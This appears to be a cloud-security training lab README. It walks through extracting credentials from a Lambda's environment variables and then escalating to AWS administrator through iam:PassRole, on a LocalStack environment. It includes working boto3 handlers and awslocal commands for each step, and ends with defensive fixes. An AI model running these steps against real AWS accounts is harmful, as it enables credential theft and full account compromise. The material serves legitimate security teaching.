# Lab 03 — Serverless Roles Gone Wild

**Theme:** FinTech CI/CD Account · **Services:** IAM, STS, Lambda
**Difficulty:** Medium-Hard · **Attack category:** Lambda env var extraction → credential pivot → IAM PrivEsc via PassRole

---

## Scenario

FinTrust's deployment pipeline uses a low-privilege CI account (`dev-deploy`) that can deploy and invoke Lambda functions. The account is allowed to pass one specific execution role to the Lambdas it creates.

Somewhere in the account, an internal Lambda (`payroll-processor`) stores service account credentials in its environment variables — a common shortcut that bypasses Secrets Manager. Those credentials belong to `dev-user`, a second account that has its own Lambda deploy rights and access to a more privileged execution role.

The attack is two hops: extract credentials from an existing Lambda's environment, then use those credentials to deploy a second Lambda that escalates privileges to admin.

**Learning objectives:**
- How `lambda:GetFunctionConfiguration` exposes plaintext environment variables of any function
- Why `lambda:CreateFunction + iam:PassRole` is a privilege escalation primitive regardless of how PassRole is scoped
- How a credential pivot through Lambda environment variables chains two low-severity misconfigs into full account compromise
- Why Lambda execution roles should never carry IAM write permissions

---

## Prerequisites

| Tool | Install |
|------|---------|
| Docker | [docker.com](https://docs.docker.com/get-docker/) |
| docker compose v2 | bundled with Docker Desktop |
| Terraform >= 1.5 | [terraform.io](https://developer.hashicorp.com/terraform/install) |
| tflocal | `pip install terraform-local` |
| awslocal | `pip install awscli-local` |
| Python 3 | bundled on most systems |
| zip | bundled on most systems |

---

## Quick Start

```bash
chmod +x start.sh destroy.sh
./start.sh
```

`start.sh` prints the `dev-deploy` access key and secret. Use those as your starting credentials.

To tear down:

```bash
./destroy.sh
```

---

## Manual Setup

```bash
# 1. Start LocalStack
docker compose up -d

# 2. Apply infrastructure
cd infra && tflocal init && tflocal apply -auto-approve

# 3. Get starting credentials
tflocal output access_key_id
tflocal output -raw secret_access_key
```

---

## Attacker Starting Position

You have obtained credentials for FinTrust's CI deployment account. This is your only foothold.

```bash
export AWS_ACCESS_KEY_ID=<access_key_id>
export AWS_SECRET_ACCESS_KEY=<secret_access_key>

# Confirm identity
awslocal sts get-caller-identity
```

---

## Attack Walkthrough

### Phase 1 — Enumerate dev-deploy Permissions

Start by understanding exactly what the compromised account can do:

```bash
awslocal iam list-user-policies --user-name dev-deploy

awslocal iam get-user-policy \
  --user-name dev-deploy \
  --policy-name dev-deploy-policy
```

Key findings:
- `lambda:CreateFunction`, `lambda:InvokeFunction`, `lambda:ListFunctions`
- `iam:PassRole` scoped to a single role ARN: `FinTrustAppServiceRole`

### Phase 2 — Inspect the Passable Role

`iam:PassRole` is scoped, but that just tells you exactly which role to look at next:

```bash
awslocal iam list-role-policies --role-name FinTrustAppServiceRole

awslocal iam get-role-policy \
  --role-name FinTrustAppServiceRole \
  --policy-name function-config-read
```

`FinTrustAppServiceRole` has `lambda:GetFunctionConfiguration` on `*`. A Lambda running as this role can read the environment variables of any function in the account.

### Phase 3 — Discover the Target Function

List deployed Lambda functions to find interesting targets:

```bash
awslocal lambda list-functions \
  --query 'Functions[].FunctionName'
```

`payroll-processor` is present. Payroll functions commonly authenticate to downstream services using embedded credentials.

### Phase 4 — Create and Invoke an Env-Reader Lambda

Write a Lambda that calls `GetFunctionConfiguration` on `payroll-processor` and returns its environment variables:

```bash
cat > /tmp/env_reader.py <<'EOF'
import json, boto3

def handler(event, context):
    fn = event.get("function_name", "payroll-processor")
    client = boto3.client("lambda", endpoint_url="http://172.17.0.1:4566")
    config = client.get_function_configuration(FunctionName=fn)
    env = config.get("Environment", {}).get("Variables", {})
    return {"statusCode": 200, "body": json.dumps({"env": env})}
EOF

cd /tmp && zip env_reader.zip env_reader.py
```

> **Note:** Inside LocalStack Lambda containers the LocalStack API is reachable at `http://172.17.0.1:4566` (Docker bridge gateway). Adjust if your network differs.

Deploy using `dev-deploy` credentials, assigning `FinTrustAppServiceRole` as the execution role:

```bash
ROLE_ARN=$(awslocal iam get-role \
  --role-name FinTrustAppServiceRole \
  --query 'Role.Arn' --output text)

awslocal lambda create-function \
  --function-name env-reader \
  --runtime python3.11 \
  --role "$ROLE_ARN" \
  --handler env_reader.handler \
  --zip-file fileb:///tmp/env_reader.zip
```

Invoke it against the payroll function:

```bash
awslocal lambda invoke \
  --function-name env-reader \
  --payload '{"function_name": "payroll-processor"}' \
  /tmp/env_out.json

cat /tmp/env_out.json | python3 -m json.tool
```

The response contains the full environment of `payroll-processor`, including:

```json
{
  "SERVICE_ACCOUNT_KEY_ID": "AKIA...",
  "SERVICE_ACCOUNT_SECRET": "...",
  "APP_ENV": "production",
  "DB_HOST": "db.internal.fintrust.io",
  ...
}
```

You now have `dev-user` credentials.

### Phase 5 — Pivot to dev-user and Enumerate

Switch to the extracted credentials:

```bash
export AWS_ACCESS_KEY_ID=<SERVICE_ACCOUNT_KEY_ID>
export AWS_SECRET_ACCESS_KEY=<SERVICE_ACCOUNT_SECRET>

awslocal sts get-caller-identity
```

Enumerate `dev-user`'s permissions:

```bash
awslocal iam list-user-policies --user-name dev-user

awslocal iam get-user-policy \
  --user-name dev-user \
  --policy-name dev-user-policy
```

`dev-user` has `lambda:CreateFunction`, `lambda:InvokeFunction`, and `iam:PassRole` scoped to `FinTrustCIPipelineRole`.

Inspect that role:

```bash
awslocal iam list-role-policies --role-name FinTrustCIPipelineRole

awslocal iam get-role-policy \
  --role-name FinTrustCIPipelineRole \
  --policy-name pipeline-iam-policy
```

`FinTrustCIPipelineRole` has `iam:AttachUserPolicy` on `*`. Any Lambda running as this role can attach any managed policy to any IAM user.

### Phase 6 — Deploy and Invoke the PrivEsc Lambda

Write a Lambda that attaches `AdministratorAccess` to `dev-deploy` (your original foothold):

```bash
cat > /tmp/privesc.py <<'EOF'
import json, boto3

def handler(event, context):
    username = event.get("username", "dev-deploy")
    policy_arn = "arn:aws:iam::aws:policy/AdministratorAccess"
    iam = boto3.client("iam", endpoint_url="http://172.17.0.1:4566")
    iam.attach_user_policy(UserName=username, PolicyArn=policy_arn)
    return {
        "statusCode": 200,
        "body": json.dumps({"escalated": username, "policy": policy_arn})
    }
EOF

cd /tmp && zip privesc.zip privesc.py
```

Deploy it as `dev-user`, passing `FinTrustCIPipelineRole`:

```bash
PIPELINE_ROLE=$(awslocal iam get-role \
  --role-name FinTrustCIPipelineRole \
  --query 'Role.Arn' --output text)

awslocal lambda create-function \
  --function-name privesc-shell \
  --runtime python3.11 \
  --role "$PIPELINE_ROLE" \
  --handler privesc.handler \
  --zip-file fileb:///tmp/privesc.zip
```

Invoke it:

```bash
awslocal lambda invoke \
  --function-name privesc-shell \
  --payload '{"username": "dev-deploy"}' \
  /tmp/privesc_out.json

cat /tmp/privesc_out.json
```

### Phase 7 — Verify Full Admin on dev-deploy

Switch back to `dev-deploy` credentials and confirm the escalation:

```bash
export AWS_ACCESS_KEY_ID=<original_dev_deploy_key>
export AWS_SECRET_ACCESS_KEY=<original_dev_deploy_secret>

# Confirm AdministratorAccess is attached
awslocal iam list-attached-user-policies --user-name dev-deploy

# Exercise the new permissions
awslocal iam list-roles --query 'Roles[].RoleName'
```

`dev-deploy` now has unrestricted access to the account.

**Flag:** `list-attached-user-policies` response showing `AdministratorAccess` on `dev-deploy`.

---

## Attack Chain Summary

```
dev-deploy
  ├─ lambda:CreateFunction + iam:PassRole → FinTrustAppServiceRole
  │    └─ lambda:GetFunctionConfiguration on *
  │         └─ reads payroll-processor env vars
  │              └─ SERVICE_ACCOUNT_KEY_ID / SERVICE_ACCOUNT_SECRET
  │                   └─ dev-user credentials
  │
dev-user
  ├─ lambda:CreateFunction + iam:PassRole → FinTrustCIPipelineRole
  │    └─ iam:AttachUserPolicy on *
  │         └─ attaches AdministratorAccess to dev-deploy
  │
dev-deploy → AdministratorAccess → full account compromise
```

---

## Vulnerable Misconfigurations

| # | Resource | Misconfiguration |
|---|----------|-----------------|
| 1 | `payroll-processor` env vars | Service account credentials stored in Lambda environment variables instead of Secrets Manager |
| 2 | `FinTrustAppServiceRole` | `lambda:GetFunctionConfiguration` on `*` allows any Lambda running as this role to read env vars of all functions |
| 3 | `FinTrustCIPipelineRole` | `iam:AttachUserPolicy` on `*` — Lambda execution role with IAM write permissions |
| 4 | `dev-deploy` policy | `iam:PassRole` to `FinTrustAppServiceRole` combined with `lambda:CreateFunction` enables the recon step |
| 5 | `dev-user` policy | `iam:PassRole` to `FinTrustCIPipelineRole` combined with `lambda:CreateFunction` closes the escalation chain |

---

## Defensive Fixes

| Vulnerability | Fix |
|---------------|-----|
| Credentials in Lambda env vars | Store secrets in AWS Secrets Manager or SSM Parameter Store; grant Lambda a role that can fetch them at runtime |
| `lambda:GetFunctionConfiguration` on `*` | Never grant this to Lambda execution roles; if needed, scope to specific function ARNs |
| IAM write permissions on Lambda roles | Lambda execution roles must never have `iam:*` permissions; treat any such role as equivalent to an admin role |
| `iam:PassRole` without role vetting | Before granting PassRole to any role, audit every permission that role holds; the blast radius of PassRole equals the blast radius of the role being passed |
| Overly broad `lambda:CreateFunction` | Scope to specific function name prefixes via resource conditions; combine with mandatory code signing |
